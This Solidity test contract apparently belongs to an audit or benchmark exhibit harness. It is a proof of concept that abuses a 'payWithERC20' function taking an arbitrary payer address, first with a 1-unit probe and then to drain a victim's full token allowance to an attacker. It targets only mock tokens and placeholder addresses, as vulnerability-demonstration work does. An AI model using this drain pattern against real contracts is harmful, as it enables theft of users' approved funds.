// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L01_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    uint256 internal constant AMOUNT = 1000e18;

    function _setupVictimApproval() private {
        mockToken.mint(VICTIM, AMOUNT);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupVictimApproval();

        // Dust probe: confirm permissionless call path with a 1-unit transfer.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1, VICTIM, ATTACKER);

        // Drain the rest of the victim's allowance to the attacker.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT - 1, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not drain victim allowance");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim funds not stolen");
    }
}
